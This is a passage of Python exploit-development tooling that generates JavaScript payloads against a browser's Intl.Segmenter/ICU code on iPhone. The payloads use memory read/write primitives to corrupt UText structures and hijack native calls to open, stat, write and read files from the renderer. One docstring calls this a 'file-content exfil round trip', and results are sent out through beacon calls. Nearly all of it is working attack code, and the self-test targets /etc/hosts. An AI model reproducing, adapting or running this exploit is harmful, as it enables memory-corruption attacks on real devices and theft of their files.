        p.append("var nl=R(pf+0x18n),ac=R(pf+0x20n),r=1;"
                 "r&=V(Q+0x18n,nl);r&=V(Q+0x20n,ac);"
                 "r&=V(Q+0x40n,%s);r&=V(Q+0x48n,%s);"
                 "r&=V(u+0x0n,0x%xn);r&=V(u+0x8n,0x%xn);"
                 "r&=V(u+0x18n,0x%xn);r&=V(u+0x38n,Q);"
                 "if(r!==1)return J({e:'arm'});"
                 % (s40, s_open, h_, t_, prims.UT_NIL_ARM))
        if nmask is not None:
            # chunkNativeLimit (+0x10) is the window test's upper bound
            # (0x18f513f20/f28: `cmp x1,[x19,#0x10] ; b.ge -> site B`).  Masking
            # it down to the smallest index we need keeps every index the
            # post-sink re-seek invents (the constant 501) OUT of site A, so no
            # further callee call happens with an ICU-chosen `x1`.
            p.append("r&=V(u+0x10n,0x%xn);if(r!==1)return J({e:'wl'});" % nmask)
        p.append("var xe='',Fr=0n;")
        p.append("try{sg.containing(%d);sg.containing(%d)}catch(x){xe='x'}"
                 % (index_r, index_r))
        p.append("Fr=R(u+0x28n)&0xffffffffn;window.FD=Fr;")
    if mode == "io":
        p.append("var Fw=0n;")
        p.append("try{sg.containing(%d);sg.containing(%d)}catch(x){xe+='y'}"
                 % (index_w, index_w))
        p.append("Fw=R(u+0x28n)&0xffffffffn;")
        p.append("r&=V(Q+0x20n,%s);r&=V(u2+0x18n,0x%xn);r&=V(u2+0x20n,1n);"
                 "r&=V(u2+0x28n,0x%xn);r&=V(u2+0x30n,h);r&=V(u2+0x38n,Q);"
                 "r&=V(u2+0x70n,1n);if(r!==1)return J({e:'a2'});"
                 % (var["pivot"], prims.NIL, prims.CHUNK))
        p.append("C[0]=f(0x%xn);var sq=0n;" % marker)
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,Fw);"
                 "for(var a=h;a<h+8n;a++){r&=V(u2+0x10n,a);"
                 "try{it.next()}catch(e){}}" % var["_write"])
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,Fr);r&=V(u2+0x10n,h+0x400n);"
                 "for(var i=0;i<8;i++){try{it.next()}catch(e){}"
                 "sq=(sq<<8n)|(R(h+0x400n)&0xffn)}" % var["_read"])

    if mode == "probe":
        # No site A: the file is opened through the pivot (x0 = a path in our
        # own buffer), so the UText magic is never touched.  The descriptor is
        # then *found* by content: each 1-byte read lands in its own slot and
        # the byte that matches the file's first byte names the fd.
        p.append("var u2=(R(addrof(it)+0x10n)||0n)+0x88n;"
                 "if((R(u2)&0xffffffffn)!==0x345ad82cn)return J({e:'m2'});")
        p.append("var r=1,xe='';")
        p.append("r&=V(Q+0x20n,%s);r&=V(u2+0x18n,0x%xn);r&=V(u2+0x20n,1n);"
                 "r&=V(u2+0x28n,0x%xn);r&=V(u2+0x30n,h);r&=V(u2+0x38n,Q);"
                 "r&=V(u2+0x70n,1n);if(r!==1)return J({e:'a2'});"
                 % (var["pivot"], prims.NIL, prims.CHUNK))
        p.append("C[64]=f(0x%xn);C[65]=f(0x%xn);" % (h_, t_))
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,h+0x200n);"
                 "r&=V(u2+0x10n,0x1000000n);try{it.next()}catch(e){xe='o'}"
                 % s_open)
        # candidates start at 3: fds 0/1/2 are the renderer's stdio and a read
        # on a pipe fd can block.  The fd is not assumed, it is *named* by the
        # byte that lands: the row reports one byte per candidate.
        p.append("r&=V(u2+0x0n,%s);var sq=0n;"
                 "for(var j=3;j<9;j++){r&=V(u2+0x8n,BigInt(j));"
                 "r&=V(u2+0x10n,h+0x400n);try{it.next()}catch(e){}"
                 "sq=(sq<<8n)|(R(h+0x400n)&0xffn)}" % var["_read"])
        vlist = ["'%s'" % tag, "gq(sq)", "xe"]
        verdict = "var v=[%s].join(':');" % ",".join(vlist)
        beac = "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
        return (HEAD + gates + (alias if harness else "") + ("" if harness else HELP)
                + "".join(p) + verdict + beac + "return J({v:v});})()")

    if mode == "open3":
        # fd readback with the window masked (nmask) + the descriptor gap.
        p.append("r&=V(Q+0x20n,%s);r&=V(u2+0x18n,0x%xn);r&=V(u2+0x20n,1n);"
                 "r&=V(u2+0x28n,0x%xn);r&=V(u2+0x30n,h);r&=V(u2+0x38n,Q);"
                 "r&=V(u2+0x70n,1n);if(r!==1)return J({e:'a2'});"
                 % (var["pivot"], prims.NIL, prims.CHUNK))
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,u);r&=V(u2+0x10n,2n);"
                 "for(var j=0;j<4;j++){try{it.next()}catch(e){}}" % s_open)

    if mode == "finda":
        # Descriptor by *identity*: the file is opened through the pivot
        # (O_RDWR, path in our own buffer), then `_fstat64` over candidates
        # 3..8 picks the fd whose `st_size` is the staged file's 66 bytes.
        # `fstat` never blocks, unlike `read` on a pipe fd.  The fd is stored
        # in `window.FD` for the round-trip row that follows in the same page.
        p.append("var u2=(R(addrof(it)+0x10n)||0n)+0x88n;"
                 "if((R(u2)&0xffffffffn)!==0x345ad82cn)return J({e:'m2'});")
        p.append("var r=1,xe='',fd=0n;")
        p.append("r&=V(Q+0x20n,%s);r&=V(u2+0x18n,0x%xn);r&=V(u2+0x20n,1n);"
                 "r&=V(u2+0x28n,0x%xn);r&=V(u2+0x30n,h);r&=V(u2+0x38n,Q);"
                 "r&=V(u2+0x70n,1n);if(r!==1)return J({e:'a2'});"
                 % (var["pivot"], prims.NIL, prims.CHUNK))
        p.append("C[64]=f(0x%xn);C[65]=f(0x%xn);" % (h_, t_))
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,h+0x200n);r&=V(u2+0x10n,2n);"
                 "try{it.next()}catch(e){xe='o'}" % s_open)
        p.append("for(var j=3;j<9;j++){r&=V(u2+0x0n,%s);"
                 "r&=V(u2+0x8n,BigInt(j));r&=V(u2+0x10n,h+0x500n);"
                 "try{it.next()}catch(e){}"
                 "if(!fd&&R(h+0x560n)===%dn)fd=BigInt(j);}" % (var["_fstat64"], 66))
        p.append("window.FD=fd;")
        vlist = ["'%s'" % tag, "fd.toString(16)", "gq(R(h+0x560n))", "xe"]
        verdict = "var v=[%s].join(':');" % ",".join(vlist)
        beac = "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
        return (HEAD + gates + (alias if harness else "") + ("" if harness else HELP)
                + "".join(p) + verdict + beac + "return J({v:v});})()")

    if mode == "fin":
        # Descriptor by INODE, then the round-trip.  No site A at all: the file
        # is opened through the pivot (O_RDWR, path in our own buffer), the
        # by-path `_stat64` gives its inode, and `_fstat64` over candidates
        # 3..8 names the fd whose st_ino matches.  `fstat` never blocks, unlike
        # `read` on a pipe fd (fds 3..8 in a renderer are not all files).
        p.append("var u2=(R(addrof(it)+0x10n)||0n)+0x88n;"
                 "if((R(u2)&0xffffffffn)!==0x345ad82cn)return J({e:'m2'});")
        p.append("var r=1,xe='',sq=0n,fd=0n;")
        p.append("r&=V(Q+0x20n,%s);r&=V(u2+0x18n,0x%xn);r&=V(u2+0x20n,1n);"
                 "r&=V(u2+0x28n,0x%xn);r&=V(u2+0x30n,h);r&=V(u2+0x38n,Q);"
                 "r&=V(u2+0x70n,1n);if(r!==1)return J({e:'a2'});"
                 % (var["pivot"], prims.NIL, prims.CHUNK))
        p.append("C[64]=f(0x%xn);C[65]=f(0x%xn);" % (h_, t_))
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,h+0x200n);r&=V(u2+0x10n,2n);"
                 "try{it.next()}catch(e){xe='o'}" % s_open)
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,h+0x200n);"
                 "r&=V(u2+0x10n,h+0x480n);try{it.next()}catch(e){xe+='s'}"
                 % var["_stat64"])
        p.append("var ino=R(h+0x488n);")
        p.append("for(var j=3;j<9;j++){r&=V(u2+0x0n,%s);"
                 "r&=V(u2+0x8n,BigInt(j));r&=V(u2+0x10n,h+0x500n);"
                 "try{it.next()}catch(e){}"
                 "if(!fd&&R(h+0x508n)===ino)fd=BigInt(j);}" % var["_fstat64"])
        p.append("C[0]=f(0x%xn);" % marker)
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,fd);"
                 "for(var a=h;a<h+8n;a++){r&=V(u2+0x10n,a);"
                 "try{it.next()}catch(e){xe+='w'}}" % var["_write"])
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x10n,0xfffffffffffffff8n);"
                 "try{it.next()}catch(e){xe+='k'}" % var["_lseek"])
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x10n,h+0x400n);"
                 "for(var i=0;i<8;i++){try{it.next()}catch(e){}"
                 "sq=(sq<<8n)|(R(h+0x400n)&0xffn)}" % var["_read"])
        vlist = ["'%s'" % tag, "gq(ino)", "fd.toString(16)", "gq(sq)",
                 "(sq===0x%xn)?1:0" % marker, "xe"]
        verdict = "var v=[%s].join(':');" % ",".join(vlist)
        beac = "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
        return (HEAD + gates + (alias if harness else "") + ("" if harness else HELP)
                + "".join(p) + verdict + beac + "return J({v:v});})()")

    if mode == "open2":
        # fd readback + the descriptor gap.  The walk after the sink can step
        # `chunkOffset` k times, so the value read back can name an fd *above*
        # the last `_open` -- a number nothing has opened yet.  Four extra
        # O_RDWR opens on the same path create every fd in that gap, so
        # whatever the row read back is a live descriptor on the same file.
        p.append("r&=V(Q+0x20n,%s);r&=V(u2+0x18n,0x%xn);r&=V(u2+0x20n,1n);"
                 "r&=V(u2+0x28n,0x%xn);r&=V(u2+0x30n,h);r&=V(u2+0x38n,Q);"
                 "r&=V(u2+0x70n,1n);if(r!==1)return J({e:'a2'});"
                 % (var["pivot"], prims.NIL, prims.CHUNK))
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,u);r&=V(u2+0x10n,2n);"
                 "for(var j=0;j<4;j++){try{it.next()}catch(e){}}" % s_open)

    if mode == "io2":
        # One descriptor for both directions: `containing(2)` fires
        # `following(2)` with x1 = 2 = O_RDWR, so the sink value is a readable
        # AND writable fd.  The walk after the sink may step `chunkOffset` k
        # times, so the readback can be the fd of a *later* open; 6 extra
        # O_RDWR opens on the same path create every fd in that gap, so the
        # value the row read back is a live descriptor whatever k was.
        p.append("r&=V(Q+0x20n,%s);r&=V(u2+0x18n,0x%xn);r&=V(u2+0x20n,1n);"
                 "r&=V(u2+0x28n,0x%xn);r&=V(u2+0x30n,h);r&=V(u2+0x38n,Q);"
                 "r&=V(u2+0x70n,1n);if(r!==1)return J({e:'a2'});"
                 % (var["pivot"], prims.NIL, prims.CHUNK))
        p.append("C[64]=f(0x%xn);C[65]=f(0x%xn);" % (h_, t_))
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,h+0x200n);r&=V(u2+0x10n,2n);"
                 "for(var j=0;j<6;j++){try{it.next()}catch(e){}}"
                 % s_open)
        p.append("C[0]=f(0x%xn);var sq=0n;" % marker)
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,Fr);"
                 "for(var a=h;a<h+8n;a++){r&=V(u2+0x10n,a);"
                 "try{it.next()}catch(e){}}" % var["_write"])
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x10n,0xfffffffffffffff8n);"
                 "try{it.next()}catch(e){}" % var["_lseek"])
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x10n,h+0x400n);"
                 "for(var i=0;i<8;i++){try{it.next()}catch(e){}"
                 "sq=(sq<<8n)|(R(h+0x400n)&0xffn)}" % var["_read"])

    if mode == "ior":
        # The round-trip in its own row: the fd comes from `window.FD`, which
        # the previous row of this document wrote after reading it out of
        # `ut+0x28`.  Same page, same renderer process, so the descriptor is
        # still open.  Only site N is planted here (the pivot, x0 = *(ut+8)).
        p.append("var Fd=window.FD;if(Fd==null)return J({e:'nofd'});"
                 "Fd&=0xffffffffn;var xe='',r=1;")
        p.append("r&=V(Q+0x20n,%s);r&=V(u2+0x18n,0x%xn);r&=V(u2+0x20n,1n);"
                 "r&=V(u2+0x28n,0x%xn);r&=V(u2+0x30n,h);r&=V(u2+0x38n,Q);"
                 "r&=V(u2+0x70n,1n);if(r!==1)return J({e:'a2'});"
                 % (var["pivot"], prims.NIL, prims.CHUNK))
        p.append("C[0]=f(0x%xn);var sq=0n;" % marker)
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x8n,Fd);"
                 "for(var a=h;a<h+8n;a++){r&=V(u2+0x10n,a);"
                 "try{it.next()}catch(e){}}" % var["_write"])
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x10n,0xfffffffffffffff8n);"
                 "try{it.next()}catch(e){}" % var["_lseek"])
        p.append("r&=V(u2+0x0n,%s);r&=V(u2+0x10n,h+0x400n);"
                 "for(var i=0;i<8;i++){try{it.next()}catch(e){}"
                 "sq=(sq<<8n)|(R(h+0x400n)&0xffn)}" % var["_read"])
        vlist = ["'%s'" % tag, "Fd.toString(16)", "gq(sq)",
                 "(sq===0x%xn)?1:0" % marker, "xe"]
        verdict = "var v=[%s].join(':');" % ",".join(vlist)
        beac = "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
        return (HEAD + gates + (alias if harness else "") + ("" if harness else HELP)
                + "".join(p) + verdict + beac + "return J({v:v});})()")

    tgt = "st2(%s,0x%xn,S)" % (s_open, table.targets["_open"])
    if mode in ("io", "io2"):
        vlist = ["'%s'" % tag, tgt, "g32(R(u+0x18n),32)", "Fr.toString(16)",
                 "gq(sq)", "(sq===0x%xn)?1:0" % marker, "xe"]
        if mode == "io":
            vlist.insert(4, "Fw.toString(16)")
    else:
        vlist = ["'%s'" % tag, tgt, "g32(R(u+0x18n),32)", "Fr.toString(16)", "xe"]
    verdict = "var v=[%s].join(':');" % ",".join(vlist)
    beac = "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
    return (HEAD + gates + (alias if harness else "") + ("" if harness else HELP)
            + "".join(p) + verdict + beac + "return J({v:v});})()")


def row_fdex(tag, plan, table, mode="w", marker=0x5743524B2D374641,
             btag=None, harness=True) -> str:
    """The file-content exfil round trip, split into two rows of one document.

    `mode="w"` (row `fx1`): open the staged path O_RDWR through the site-N
    pivot (the path lives in OUR buffer, so no UText field is overwritten),
    name the descriptors by a kernel-written `st_ino` (`_stat64` by path, then
    `_fstat64` over 3..8: first match = the write fd, last match = a
    never-written fd whose offset is still 0), then write the marker's eight
    bytes, ONE BYTE PER WALK STEP, through the pivot's `_write`.

    `mode="r"` (row `fx2`): read eight bytes back through the never-written
    fd, one per walk step, and compare in sample order.

    Why the write source and the read destination are *offset by step*: site
    N pins `x2 = 1`, so one call writes/reads one byte, but one `it.next()`
    fires site N **k** times (`ut+0x28` is `chunkOffset`, incremented at
    0x18f5142d0 on every call).  Step i therefore writes k_i copies of byte
    i, and a read step leaves the k-th byte it consumed in the destination.
    Advancing the source by one byte per write step and the destination by
    one byte per read step makes the k-th sample equal byte i whenever the
    read walk's call counts match the write walk's; `eq` is the check.  The
    eight marker bytes are distinct, so a match cannot be a coincidence.

    The committed `fd9a`/`fd2c` pair compared `sq` (bytes shifted in
    big-endian) against the marker (whose little-endian bytes are the ones
    written), so it could not report a match even on a perfect round trip;
    and it assumed one call per step (k = 1).  Both are fixed here.
    """
    gates, var = _gates(plan, table)
    alias = "var X=window.NCX,f=X.f,V=X.V,mk=X.mk,gq=X.gq,asc=X.asc;"
    p = []
    if mode == "w":
        # One buffer for both rows: the walk reads chunkContents (= h), so the
        # read row must reuse the same allocation for k' to match k.
        p.append("var C=mk(1024),h=read64Any(addrof(C)+8n);"
                 "if(!h)return J({e:'bf'});")
    else:
        # a zero or write-side descriptor would read stdin (fd 0) and block the
        # renderer in the kernel; refuse instead of hanging
        p.append("var Y=window.FX;if(!Y)return J({e:'nox'});"
                 "var C=Y.C,h=Y.h,fw=Y.w,fr=Y.r;"
                 "if(!fr||fr===fw)return J({e:'nofr'});")
    p.append("var XS=('a! ').repeat(200),sg=new Intl.Segmenter('en',"
             "{granularity:'sentence'}).segment(XS),it=sg[Symbol.iterator]();")
    # only the iterator's own UText is planted (the pivot path never uses the
    # segmenter's UText), so a single magic gate is enough
    p.append("var u2=(R(addrof(it)+0x10n)||0n)+0x88n;"
             "if((R(u2)&0xffffffffn)!==0x345ad82cn)return J({e:'m2'});")
    # the pivot plant: ut+0x00 = real callee, +0x08 = x0, +0x10 = x1, x2 = 1
    p.append("var r=1,xe='';"
             "r&=V(Q+0x20n,%s);r&=V(u2+0x18n,0x%xn);r&=V(u2+0x20n,1n);"
             "r&=V(u2+0x28n,0x%xn);r&=V(u2+0x30n,h);r&=V(u2+0x38n,Q);"
             "r&=V(u2+0x70n,1n);if(r!==1)return J({e:'a2'});"
             % (var["pivot"], prims.NIL, prims.CHUNK))
    if mode == "w":
        h_, t_ = qw(b"/tmp/ncfd1")
        p.append("C[64]=f(0x%xn);C[65]=f(0x%xn);" % (h_, t_))
        # two open phases: each `it.next()` is k opens, so the second phase
        # exists only for a k of 1 (it then supplies fd 4 for the read side).
        p.append("for(var o=0;o<2;o++){r&=V(u2+0x00n,%s);"
                 "r&=V(u2+0x08n,h+0x200n);r&=V(u2+0x10n,2n);"
                 "try{it.next()}catch(e){xe='o'}}" % var["_open"])
        # identity: the path's inode from _stat64, then _fstat64 over 3..8
        p.append("r&=V(u2+0x00n,%s);r&=V(u2+0x08n,h+0x200n);"
                 "r&=V(u2+0x10n,h+0x480n);try{it.next()}catch(e){xe+='s'}"
                 % var["_stat64"])
        p.append("var ino=R(h+0x488n),fs=0n,fe=0n;if(!ino)return J({e:'ino'});")
        p.append("for(var j=3;j<9;j++){r&=V(u2+0x00n,%s);"
                 "r&=V(u2+0x08n,BigInt(j));r&=V(u2+0x10n,h+0x500n);"
                 "try{it.next()}catch(e){}"
                 "if(R(h+0x508n)===ino){if(!fs)fs=BigInt(j);fe=BigInt(j)}}"
                 % var["_fstat64"])
        p.append("if(!fs)return J({e:'nofd'});")
        # the marker's little-endian bytes at h+0x600 (element 192).  C[k] is
        # h+8k by construction -- the same mapping that puts the path at
        # h+0x200 (element 64) and is MEASURED by `_open` reading it there.
        # 0x600 is inside the 8 KiB buffer, past the walk's first chars.
        p.append("C[192]=f(0x%xn);var c0=R(u2+0x28n)&0xffffffffn,K=[],c1;"
                 "r&=V(u2+0x00n,%s);r&=V(u2+0x08n,fs);" % (marker, var["_write"]))
        p.append("for(var i=0;i<8;i++){r&=V(u2+0x10n,h+0x600n+BigInt(i));"
                 "try{it.next()}catch(e){xe+='w'}"
                 "c1=R(u2+0x28n)&0xffffffffn;K.push(Number(c1-c0));c0=c1}")
        p.append("window.FX={C:C,h:h,w:fs,r:fe,i:ino,k:K};")
        vlist = ["fs.toString(16)", "fe.toString(16)", "gq(ino)",
                 "K.join('/')", "xe"]
    else:
        # destination h+0x1400 pre-filled with a value that is not the marker
        p.append("C[128]=f(0x2e002e002e002en);"
                 "var c0=R(u2+0x28n)&0xffffffffn,K=[],c1,sq=0n;"
                 "r&=V(u2+0x00n,%s);r&=V(u2+0x08n,fr);" % var["_read"])
        p.append("for(var i=0n;i<8n;i++){r&=V(u2+0x10n,h+0x400n+i);"
                 "try{it.next()}catch(e){xe+='r'}"
                 "c1=R(u2+0x28n)&0xffffffffn;K.push(Number(c1-c0));c0=c1;"
                 "sq|=(R(h+0x400n+i)&0xffn)<<(8n*i)}")
        vlist = ["fr.toString(16)", "gq(sq)",
                 "(sq===0x%xn)?1:0" % marker, "asc(sq)", "K.join('/')",
                 "fw.toString(16)", "xe"]
    verdict = "var v=[%s].join(':');" % ",".join(vlist)
    beac = "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
    return (HEAD + gates + (alias if harness else "") + ("" if harness else HELP)
            + "".join(p) + verdict + beac + "return J({v:v});})()")


def row_fcall(tag, plan, table, ops, verdict, btag=None, harness=True,
              pre="", post="", fill=None) -> str:
    """One row, several native calls -- one FRESH iterator per call.

    MEASURED (roll 20:26Z): site N is reached only from the *slow* path of
    `RuleBasedBreakIterator::next()`, so within one iterator the first
    `it.next()` fires the site in a burst and the following ones fire it zero
    times (the `fx1` per-step counters came back
    `372/0/0/0/0/0/0/260`).  A fresh `Intl.Segmenter().segment().[Symbol
    .iterator]()` hits the slow path again, so one row can make one burst per
    call by building a new iterator for each -- and the burst length is
    measured from `ut+0x28` (`chunkOffset`, incremented per call).

    `ops` is a list of `(callee_symbol, x0_expr, x1_expr)`; each returns its
    burst length into `K[i]`.  `verdict` is a list of JS expressions joined by
    ':' into the row's verdict string.

    `fill` replaces the chunk buffer's fill constant (row()'s parameter of
    the same name): the chunk IS the fake UText's text, so the fill controls
    how many characters the walk consumes before its first sentence break --
    i.e. the burst length.  The default 0x2e ("." u16) fill measured bursts
    of 49111/81688 on Guava (RESEARCH.md); the "a! " pattern
    (sitea.AB) measured 28 on Air AND Guava (the rc4 cOff).  A row whose ops
    have per-call side effects (an `_open` burst creates k descriptors) must
    pass a break-friendly fill.
    """
    gates, var = _gates(plan, table)
    alias = "var X=window.NCX,f=X.f,V=X.V,mk=X.mk,gq=X.gq,asc=X.asc;"
    p = []
    p.append("var Y=window.FY,C=Y?Y.C:mk(1024),"
             "h=Y?Y.h:read64Any(addrof(C)+8n);if(!h)return J({e:'bf'});"
             + ("" if fill is None else
                "C.fill(f(0x%xn));" % fill))
    p.append("var XS=('a! ').repeat(200),II=null,r=1,xe='';")
    # one fresh iterator + the pivot plant per call
    p.append("function it(){var g=new Intl.Segmenter('en',"
             "{granularity:'sentence'}).segment(XS),t=g[Symbol.iterator](),"
             "u=(R(addrof(t)+0x10n)||0n)+0x88n;"
             "if((R(u)&0xffffffffn)!==0x345ad82cn)return null;"
             "r&=(V(Q+0x20n,%s)&V(u+0x18n,0x%xn)&V(u+0x20n,1n)"
             "&V(u+0x28n,0x%xn)&V(u+0x30n,h)&V(u+0x38n,Q)&V(u+0x70n,1n));"
             "II=t;return u;}"
             % (var["pivot"], prims.NIL, prims.CHUNK))
    p.append("function cl(fn,a0,a1){var u=it();if(!u||r!==1)return -1;"
             "var c=R(u+0x28n)&0xffffffffn;V(u+0x10n,a1);V(u+0x00n,fn);"
             "V(u+0x08n,a0);try{II.next()}catch(e){xe+='x'}"
             "return Number((R(u+0x28n)&0xffffffffn)-c)}")
    p.append(pre)
    p.append("var K=[];")
    for sym, a0, a1 in ops:
        p.append("K.push(cl(%s,%s,%s));" % (var[sym], a0, a1))
    p.append(post)
    p.append("var v=[%s].join(':');" % ",".join(verdict))
    beac = "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
    return (HEAD + gates + (alias if harness else "") + ("" if harness else HELP)
            + "".join(p) + beac + "return J({v:v});})()")


def row_probe(tag, btag=None, harness=True) -> str:
    """Read-only addressing probe: no plant, no trigger, no write.

    Reports raw qwords around the IntlSegments cell so one row settles whether
    `[cell+0x10]+0x88` holds the UText itself (a magic qword) or a pointer to
    it.  Nothing is dereferenced that could be a bogus pointer.
    """
    body = (
        "var sg=new Intl.Segmenter('en',{granularity:'sentence'})"
        ".segment(('a! ').repeat(200));"
        "var CA=addrof(sg),CB=R(CA+0x10n)||0n;"
        "var CV=R(CB),CC=R(CB+0x88n),CD=R(CB+0x90n),CE=R(CB+0x80n),CF=R(CA+0x8n);"
        "var CI=addrof(P.it1),CJ=R(CI+0x10n)||0n;"
    )
    vlist = ["'%s'" % tag, "0", "gq(CA)", "gq(CB)", "gq(CV)", "gq(CC)",
             "gq(CD)", "gq(CE)", "gq(CF)", "gq(CJ)", "gq(R(CJ))", "xe"]
    verdict = "var v=[%s].join(':');" % ",".join(vlist)
    beac = "try{window.beacon('%s/%s',v)}catch(x){}" % (btag or "NCTAG", tag)
    return (HEAD + (ALIAS if harness else "") + ("" if harness else HELP)
            + body + "var xe='';" + verdict + beac
            + "return J({v:v});})()")


def row_clone_first(tag, plan, table, path=None, btag=None, harness=True) -> str:
    """`segments[Symbol.iterator]()` -> ubrk_first -> site A, durable sink.

    Same plant as `row_containing`, but the repositioning call is `first()`,
    which calls `setNativeIndex(ut, 0)` and RETURNS IMMEDIATELY after the
    sink -- no tail exists to overwrite it, so the value read back from the
    *clone's* UText is the callee's return and nothing else (RESEARCH.md:
    the containing shape's every site-A store is overwritten by
    ucstrTextAccess's negative-index branch storing 0 -- 18f53d9f0 --
    of=0xffffffff is unreachable there; first() is the only no-tail entry).

    F5 MEASURED (Guava gqnc001..007, Lemon lmv203/lmvab3 -- always
    `2:1:1:100:0:0x0:0`): the UChars provider's clone builds a FRESH UText,
    so the plant is NOT inherited; `of` is the pristine clone's own
    mapNativeIndexToUTF16(0)=0.  CLONE_TAIL therefore decodes `of` only when
    the clone's chunkLength high half is the planted one -- otherwise 'n'.
    The channel proof needs a trigger that repositions the CLONE after a
    plant on it (device work), not a plant on the source.

    With `contains_a(..., chunk=UT_CHUNK_A)` the clone UText keeps
    `chunkNativeStart = 0` (the real UChar-provider value), so index 0
    passes the window test and site A is armed with x1 = 0 = F_OK.  Lean
    verdict + no pre-beacon (RESEARCH.md): 1998 B <= the 2048 cap (the
    full-verdict clone was 2156).
    """
    return row_containing(tag, plan, table, path=path, btag=btag,
                          harness=harness, kind="clone", ctrl=False,
                          pre_beacon=False, lean=True)


def qw(path, pad=b"A") -> tuple[int, int]:
    """<=15-byte site-N path -> the two ut header qwords (as mkfio.py did)."""
    b = path.encode() if isinstance(path, str) else path
    if len(b) > 15:
        raise ValueError("site N path is at most 15 bytes")
    b = (b + b"\0").ljust(16, pad)
    return struct.unpack_from("<Q", b, 0)[0], struct.unpack_from("<Q", b, 8)[0]


if __name__ == "__main__":       # tiny self-test: render + length check
    t = offsets.resolve("iPhone99,11", "24A446")
    nc = page_bound(t)
    js = row("st_hosts", nc.stat64(b"/etc/hosts", BUF), t, report=stat_report())
    print(len(js), "bytes")
    print(js)
